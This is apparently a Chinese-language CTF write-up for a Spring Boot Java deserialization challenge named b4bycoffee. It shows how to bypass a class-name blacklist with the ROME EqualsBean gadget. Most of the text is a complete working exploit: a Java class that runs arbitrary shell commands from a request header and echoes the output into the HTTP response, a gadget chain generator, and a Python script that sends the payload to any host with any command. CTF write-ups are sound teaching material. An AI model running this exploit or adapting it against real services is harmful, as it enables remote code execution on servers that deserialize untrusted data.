---
title: 黑名单封了 5 个 gadget，却没封住题目自己送的 toString —— b4bycoffee 反序列化题解
date: 2026-12-08 16:10:00
tags:
  - CTF
  - Web
  - Java反序列化
  - ROME
  - SpringBoot
categories:
  - CTF
description: Spring Boot 2.7.2 的一道 Java 反序列化题。黑名单按类名精确匹配，封掉了五个最常用的 gadget；但题目自己留了一个 CoffeeBean.toString() 当汇点。用没被拉黑的 ROME EqualsBean 接上，剩下的就是回显怎么写。
---

> **Web / Java 反序列化 · Spring Boot 2.7.2**
>
> 靶机：`<靶机地址已隐去>:<端口>`（竞赛实例，重开后端口与 flag 都会变，以平台下发为准）
>
> 最终 flag：`flag{19dbae4fc7808afb18bee8341c9b4ef0}`
>
> 解题链：`EqualsBean.hashCode()` → `CoffeeBean.toString()` → `defineClass` 加载自己的类 → 写回当前请求的响应

这题的第一反应是「黑名单能不能绕」，但真正省事的地方在别处：**题目自己提供了一个汇点**。`CoffeeBean.toString()` 会拿字段里的字节码 `defineClass` 再 `newInstance()`，这等于把「执行」这一步送给你了，你只需要找一个不在黑名单里的、能触发 `toString()` 的东西。

## 先看清楚给了什么

应用自己的类一共 9 个，反编译后只有三处值得看。

**入口**在 `coffeeController.order()`：

```java
if (coffee.Venti != null) {
    ByteArrayInputStream inputStream = new ByteArrayInputStream(Base64.getDecoder().decode(coffee.Venti));
    AntObjectInputStream antInputStream = new AntObjectInputStream(inputStream);
    Venti venti = (Venti) antInputStream.readObject();
    return new Message(200, venti.getcoffeeName());
}
```

**黑名单**在 `AntObjectInputStream.resolveClass()`，按类名精确匹配，五个：

```text
javax.management.BadAttributeValueExpException      最常用的 toString 触发器
com.rometools.rome.feed.impl.ObjectBean             ROME 的 getter/toString 触发器
com.rometools.rome.feed.impl.ToStringBean
com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl   最常用的"执行"类
java.lang.Runtime
```

**汇点**是题目自己的 `CoffeeBean`：

```java
public String toString() {
    CoffeeBean coffeeBean = new CoffeeBean();
    Class<?> clazz = coffeeBean.defineClass(null, this.ClassByte, 0, this.ClassByte.length);
    clazz.newInstance();
    return "A cup of Coffee --";
}
```

到这里就能看出题目的意图：黑名单堵的是「标准套路」，而 `CoffeeBean` 是主动开的口子。要注意汇点有两个限制——被加载的类必须是 public、且有公有无参构造；`ClassByte` 里只能放**一个** class 文件。

## 黑名单挡不住同包里的兄弟

依赖里有 rome 1.7.0。`ObjectBean` 和 `ToStringBean` 被拉黑了，但同一个包里的 `EqualsBean` **没在名单上**：

```java
public int hashCode()      { return this.beanHashCode(); }
public int beanHashCode()  { return this.obj.toString().hashCode(); }
```

`hashCode()` 里直接调 `obj.toString()`——这就是我要的触发器。而 `HashSet.readObject()` 读每个元素时都会调一次 `hashCode()`，入口现成。

整条链拼起来：

```text
HashSet { EqualsBean(CoffeeBean.class, CoffeeBean{ClassByte: Exp.class}) }
  HashSet.readObject
    → 元素.hashCode()      EqualsBean.hashCode()
    → obj.toString()       CoffeeBean.toString()
    → defineClass(Exp) + newInstance()      Exp 的构造函数开始执行
```

只用到 `java.util.HashSet`、ROME 和题目自己的类，黑名单里一个都没碰。

## 回显：为什么必须 flush

反序列化完控制器会做 `(Venti)` 强转，我们的对象一定转不过去，所以别指望接口的返回值，得自己写回显。

我的 `Exp` 从请求头 `X-Cmd` 拿命令执行，然后通过 Spring 的 `RequestContextHolder` 取到**当前这次请求**的 `HttpServletResponse`，把输出写进去。

关键在写法。我在本机起了一份题目服务，改 `Exp` 的回显部分做对照（命令都是 `echo hi`）：

| `Exp` 里的写法 | 收到的响应 |
|---|---|
| `write()` + `setContentLength()` + `flush()` | `200`，正文 `hi` |
| 只 `write()` | `500`，正文是 Spring Boot 的报错 JSON，命令输出没了 |
| `write()` + `flush()`，不设 `Content-Length` | `200`，输出能回来，但正文是 chunked 编码（`4\r\nhi\r\n\r\n`） |

起决定作用的是 **`flush()`**。它把缓冲区发出去，响应就此提交。之后控制器强转失败抛异常，框架按 500 处理——但已经提交的响应改不了了，客户端拿到的仍是 200 和我们的输出。

只 `write()` 不提交的话，输出还留在服务端缓冲区里，异常处理时被丢掉、换成报错页，这就是第二种情况下「命令输出去哪了」的答案。`Content-Length` 则是让响应一次定长写完，避免走分块编码。

## payload 生成时的一个自坑

本机执行 `set.add(eb)` 的时候，**同样会触发整条链**——`HashSet.add()` 也要算 `hashCode()`。第一次写的时候在这里栽了：本地就把 `Exp` 加载执行了一遍。

处理办法是先往 `ClassByte` 里放一个无害的 `Noop.class`，等 `HashSet` 构造完，再把字段换成真正的 `Exp.class`，最后用真实的 `ObjectOutputStream` 序列化。这样整个流的句柄编号由真实的序列化器生成，不会错位。

## 完整脚本

从题目 jar 一路到打印 flag，依赖只有 PATH 上的 `java` 和 `javac`：

```bash
# 打靶机，默认命令是 cat /flag
python solve.py b4bycoffee-0.0.1-SNAPSHOT.jar <HOST> <PORT>

# 换任意命令
python solve.py b4bycoffee-0.0.1-SNAPSHOT.jar <HOST> <PORT> --cmd "id; ls -la /"

# 本机起一份题目服务做自测（Windows 上命令走 cmd.exe，所以没有 flag 是正常的）
python solve.py b4bycoffee-0.0.1-SNAPSHOT.jar --local --cmd "echo hi"
```

实际输出：

```text
[*] 构造 payload，工作目录: ...\b4bycoffee\solve-work
payload bytes: 3974
[*] HTTP/1.1 200
flag{19dbae4fc7808afb18bee8341c9b4ef0}

[+] FLAG: flag{19dbae4fc7808afb18bee8341c9b4ef0}
```

```python
#!/usr/bin/env python3
"""b4bycoffee 一键复现：题目 jar -> 构造 payload -> 发送 -> 打印 flag

用法：
  python solve.py <b4bycoffee-0.0.1-SNAPSHOT.jar> <HOST> <PORT> [--cmd "命令"]   打靶机，默认命令 cat /flag
  python solve.py <b4bycoffee-0.0.1-SNAPSHOT.jar> --local [--cmd "命令"]        本机起一份题目服务做自测

依赖：PATH 上有 java 和 javac（JDK 8 及以上都行）。

原理：
  POST /b4by/coffee，JSON 的 Venti 字段 = base64(序列化对象)，服务端用 AntObjectInputStream 反序列化，
  黑名单 5 个类：BadAttributeValueExpException、rome 的 ObjectBean/ToStringBean、TemplatesImpl、Runtime。
  题目自带汇点 CoffeeBean.toString()：用字段 ClassByte 调 defineClass 并 newInstance。
  触发器用没被ban的 rome EqualsBean：hashCode() 里执行 obj.toString().hashCode()。
    HashSet{ EqualsBean(CoffeeBean.class, CoffeeBean{ClassByte: Exp.class}) }
    HashSet.readObject -> 元素.hashCode() -> EqualsBean.hashCode() -> CoffeeBean.toString() -> 加载 Exp
  Exp 从请求头 X-Cmd 取命令执行，把输出写进当前这次请求的 HTTP 响应。
"""
import base64
import json
import os
import re
import shutil
import signal
import socket
import subprocess
import sys
import time
import zipfile

# ---------------------------------------------------------------- 内嵌的 Java 源码
# 被加载到靶机上执行的类。只能是单个 class 文件：不要用内部类（匿名类会多出一个 Exp$1.class）。
EXP_JAVA = r'''
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;

public class Exp {
    public Exp() {
        go();
    }

    static void go() {
        String out;
        try {
            out = run();
        } catch (Throwable t) {
            t.printStackTrace();
            out = "EXP-ERR " + t;
        }
        try {
            respond(out);
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }

    // 本类的加载器是 CoffeeBean.toString() 里 new 出来的，看不到 BOOT-INF 里的 Spring/Tomcat 类，
    // 要用线程上下文类加载器（Spring Boot 的 LaunchedURLClassLoader）来找。
    static Class<?> load(String name) throws ClassNotFoundException {
        return Class.forName(name, true, Thread.currentThread().getContextClassLoader());
    }

    // RequestContextHolder.getRequestAttributes().getRequest() / .getResponse()
    static Object ctx(String method) throws Exception {
        Class<?> c = load("org.springframework.web.context.request.RequestContextHolder");
        Object attrs = c.getMethod("getRequestAttributes").invoke(null);
        return attrs.getClass().getMethod(method).invoke(attrs);
    }

    static String run() throws Exception {
        Object req = ctx("getRequest");
        String cmd = (String) req.getClass().getMethod("getHeader", String.class).invoke(req, "X-Cmd");
        ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", cmd);
        pb.redirectErrorStream(true);
        Process p;
        try {
            p = pb.start();
        } catch (java.io.IOException noSh) {
            p = new ProcessBuilder("cmd.exe", "/c", cmd).redirectErrorStream(true).start();   // Windows 本地自测用
        }
        InputStream in = p.getInputStream();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        long deadline = System.currentTimeMillis() + 20000;
        while (System.currentTimeMillis() < deadline && bos.size() < 60000) {
            int av = in.available();
            if (av > 0) {
                int k = in.read(buf, 0, Math.min(buf.length, av));
                if (k > 0) {
                    bos.write(buf, 0, Math.min(k, 60000 - bos.size()));
                }
            } else {
                if (!p.isAlive()) {
                    break;
                }
                Thread.sleep(20L);
            }
        }
        String tail = "";
        if (p.isAlive()) {
            p.destroyForcibly();
            tail = "\n[timeout: killed after 20s]";
        }
        return new String(bos.toByteArray(), "UTF-8") + tail;
    }

    // 设 Content-Length 并 flush：响应随即提交，之后 Spring 想写的 500 报错会被丢弃
    static void respond(String s) throws Exception {
        Object resp = ctx("getResponse");
        Class<?> rs = load("javax.servlet.ServletResponse");
        byte[] b = s.getBytes("UTF-8");
        rs.getMethod("setContentType", String.class).invoke(resp, "text/plain;charset=UTF-8");
        rs.getMethod("setContentLength", int.class).invoke(resp, b.length);
        OutputStream os = (OutputStream) rs.getMethod("getOutputStream").invoke(resp);
        os.write(b);
        os.flush();
    }
}
'''

# 生成 payload 时用来"占位"的无害类
NOOP_JAVA = r'''
public class Noop {
    public Noop() {
    }
}
'''

# 生成序列化数据。编译/运行需要 classpath：题目的 BOOT-INF/classes + rome-1.7.0.jar
GEN_JAVA = r'''
import com.example.b4bycoffee.model.CoffeeBean;
import com.rometools.rome.feed.impl.EqualsBean;
import java.io.ByteArrayOutputStream;
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashSet;

public class Gen {
    static Field classByte;

    static void setBytes(CoffeeBean cb, byte[] data) throws Exception {
        classByte.set(cb, data);
    }

    public static void main(String[] a) throws Exception {
        classByte = CoffeeBean.class.getDeclaredField("ClassByte");
        classByte.setAccessible(true);

        // set.add(eb) 在本地也会触发 EqualsBean.hashCode -> CoffeeBean.toString -> 加载 ClassByte 里的类，
        // 所以先放无害的 Noop.class，构造完再把 ClassByte 换成真正的 Exp.class。
        // 整个流都由真实的 ObjectOutputStream 写出，句柄编号自然一致。
        CoffeeBean cb = new CoffeeBean();
        setBytes(cb, Files.readAllBytes(Paths.get(a[2])));
        EqualsBean eb = new EqualsBean(CoffeeBean.class, cb);
        HashSet<Object> set = new HashSet<Object>();
        set.add(eb);
        setBytes(cb, Files.readAllBytes(Paths.get(a[0])));

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(set);
        oos.flush();
        byte[] out = bos.toByteArray();
        FileOutputStream fo = new FileOutputStream(a[1]);
        fo.write(out);
        fo.close();
        System.out.println("payload bytes: " + out.length);
    }
}
'''

# ---------------------------------------------------------------- 构造 payload


def run(cmd, **kw):
    r = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", **kw)
    if r.returncode != 0:
        sys.exit("命令失败: %s\n%s\n%s" % (" ".join(cmd[:3]), r.stdout, r.stderr))
    return r


def tool_major(name):
    """java/javac 的主版本号。兼容 "javac 27"、"java version \"1.8.0_392\""、"openjdk version \"17.0.2\"" 等"""
    r = subprocess.run([name, "-version"], capture_output=True, text=True, encoding="utf-8", errors="replace")
    m = re.search(r'(?<![\w.])(?:1\.)?(\d+)(?:\.\d+)*', r.stdout + r.stderr)
    if not m:
        sys.exit("找不到 %s，请确认 JDK 已安装并在 PATH 上（输出: %r）" % (name, (r.stdout + r.stderr).strip()))
    return int(m.group(1))


def build(jar, work):
    z = zipfile.ZipFile(jar)
    names = z.namelist()
    bean = "BOOT-INF/classes/com/example/b4bycoffee/model/CoffeeBean.class"
    rome = "BOOT-INF/lib/rome-1.7.0.jar"
    missing = [n for n in (bean, rome) if n not in names]
    if missing:
        sys.exit("jar 结构和预期不符，缺少: %s" % missing)
    z.extract(bean, work)
    z.extract(rome, work)

    for name, src in (("Exp.java", EXP_JAVA), ("Noop.java", NOOP_JAVA), ("Gen.java", GEN_JAVA)):
        with open(os.path.join(work, name), "w", encoding="utf-8") as f:
            f.write(src)

    cp = os.path.join(work, "BOOT-INF/classes") + os.pathsep + os.path.join(work, rome)
    out8 = os.path.join(work, "exp8")
    os.makedirs(out8)
    release = ["--release", "8"] if tool_major("javac") >= 9 else []      # 靶机是 Java 8，字节码必须是 52 版
    run(["javac", "-Xlint:-options"] + release + ["-d", out8,
         os.path.join(work, "Exp.java"), os.path.join(work, "Noop.java")])
    assert sorted(os.listdir(out8)) == ["Exp.class", "Noop.class"], "Exp 必须编译成单个 class 文件"
    run(["javac", "-Xlint:-options", "-cp", cp, "-d", work, os.path.join(work, "Gen.java")])
    payload = os.path.join(work, "payload.ser")
    print(run(["java", "-cp", work + os.pathsep + cp, "Gen", os.path.join(out8, "Exp.class"), payload,
               os.path.join(out8, "Noop.class")]).stdout.strip())
    with open(payload, "rb") as f:
        return f.read()


# ---------------------------------------------------------------- 发送


def send(host, port, payload, cmd, timeout=45):
    body = json.dumps({"Venti": base64.b64encode(payload).decode()})
    headers = ["POST /b4by/coffee HTTP/1.1", "Host: %s:%d" % (host, port), "Content-Type: application/json",
               "Content-Length: %d" % len(body), "Connection: close"]
    if cmd is not None:
        try:                                    # HTTP 头只能放 ASCII：其它命令用 base64 包一层
            cmd.encode("ascii")
            assert "\r" not in cmd and "\n" not in cmd
        except (UnicodeEncodeError, AssertionError):
            cmd = "echo %s | base64 -d | sh" % base64.b64encode(cmd.encode("utf-8")).decode()
        headers.append("X-Cmd: " + cmd)
    s = socket.create_connection((host, port), timeout=timeout)
    s.sendall(("\r\n".join(headers) + "\r\n\r\n" + body).encode())
    s.settimeout(timeout)
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    s.close()
    head, _, resp = data.partition(b"\r\n\r\n")
    return head.split(b"\r\n")[0].decode("latin1"), resp.decode("utf-8", "replace")


def port_open(host, port):
    try:
        socket.create_connection((host, port), timeout=1).close()
        return True
    except OSError:
        return False


def start_local(jar, port=18081):
    args = ["java"]
    if tool_major("java") >= 9:
        # 题目的 AntObjectInputStream 引用了 TemplatesImpl，JDK 9+ 上要放行模块才能构造（靶机是 JDK 8，不需要）
        args += ["--add-exports", "java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED"]
    args += ["-jar", os.path.abspath(jar), "--server.address=127.0.0.1", "--server.port=%d" % port]
    p = subprocess.Popen(args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                         start_new_session=os.name != "nt")
    for _ in range(60):
        if port_open("127.0.0.1", port):
            return p
        if p.poll() is not None:
            sys.exit("本地服务启动失败")
        time.sleep(1)
    p.kill()
    sys.exit("本地服务 60 秒内没有起来")


def stop_local(p, port):
    """结束本地服务。Windows 上 PATH 里的 java.exe 可能只是个启动器，真正的 JVM 是它的子进程，
    所以要结束整棵进程树，并以端口是否真的关闭为准。"""
    if os.name == "nt":
        subprocess.run(["taskkill", "/PID", str(p.pid), "/T", "/F"], capture_output=True)
    else:
        try:
            os.killpg(p.pid, signal.SIGKILL)
        except OSError:
            p.kill()
    p.wait(timeout=15)
    time.sleep(0.5)
    if port_open("127.0.0.1", port):                       # 兜底：按监听端口找 PID
        out = subprocess.run(["netstat", "-ano", "-p", "TCP"], capture_output=True, text=True, errors="replace").stdout
        for pid in {int(l.split()[-1]) for l in out.splitlines() if ":%d " % port in l and "LISTENING" in l}:
            subprocess.run(["taskkill", "/F", "/PID", str(pid)], capture_output=True)
    if port_open("127.0.0.1", port):
        print("[!] 警告：本地服务仍在监听 %d 端口，请手动结束它" % port)


def main():
    args = sys.argv[1:]
    if not args:
        print(__doc__)
        return
    jar, args = args[0], args[1:]
    local = "--local" in args
    args = [a for a in args if a != "--local"]
    cmd = "cat /flag"
    if "--cmd" in args:
        i = args.index("--cmd")
        cmd = args[i + 1]
        del args[i:i + 2]

    work = os.path.join(os.path.dirname(os.path.abspath(__file__)), "solve-work")
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)
    print("[*] 构造 payload，工作目录:", work)
    payload = build(jar, work)

    server = start_local(jar) if local else None
    try:
        host, port = ("127.0.0.1", 18081) if local else (args[0], int(args[1]))
        status, resp = send(host, port, payload, cmd)
    finally:
        if server:
            stop_local(server, 18081)
    print("[*] %s\n%s" % (status, resp))
    m = re.search(r"flag\{[^}]+\}", resp)
    print("\n[+] FLAG: " + m.group(0) if m else "\n[!] 响应里没有找到 flag{...}")


if __name__ == "__main__":
    main()
```

## 复现时容易踩的坑

这些是我实际卡住过的点，按发生顺序：

1. **不要手工拼序列化字节**。`HashSet` 的 capacity/loadFactor/size 包在块数据里，类数据结束标记在元素之后；而且手写的外壳会占掉接收方的句柄编号，导致后面的回引全部错位（报 `String cannot be cast to ObjectStreamClass`）。用真实的 `ObjectOutputStream` 写，拿不准就先把真实对象序列化出来对照。
2. **payload 类只能是单个 class 文件**。匿名内部类会多编译出一个 `Exp$1.class`，目标上报 `NoClassDefFoundError`。
3. **`Exp` 里用默认的 `Class.forName` 找不到 Spring 类**。`Exp` 的类加载器是 `CoffeeBean.toString()` 里 new 出来的，看不到 `BOOT-INF` 里的类，要用 `Thread.currentThread().getContextClassLoader()`。
4. **JDK 9 及以上本地跑不起这个题目**。`AntObjectInputStream` 引用了 `TemplatesImpl.class`，模块系统直接报 `IllegalAccessError`；这也反过来证明靶机只能是 Java 8。本地自测要加 `--add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED`（脚本已自动处理）。
5. **Windows 上 PATH 里的 `java.exe` 只是启动器**，真正的 JVM 是它的子进程，只结束启动器会留下服务进程。脚本按进程树结束，并检查端口是否真的关了。
6. **排查阶段不要静默 catch**。我第一版把异常全吞了，只能看到一个 500，无从下手；先 `printStackTrace()` 看服务端日志。

## 写在最后

这题的启发不是「黑名单怎么绕」，而是**出题人给的黑名单只覆盖了「标准 gadget 组合」**：`BadAttributeValueExpException` + `TemplatesImpl`、ROME 的 `ObjectBean` + `ToStringBean`，都是 ysoserial 和 java-chains 里现成的链。同一个包里换个类（`EqualsBean`）、或者借题目自己的 `toString()` 当汇点，黑名单就形同虚设。

真实世界里也是这个道理：反序列化黑名单几乎从来没真正防住过，能防的是「根本不做 Java 原生反序列化」或者上白名单。
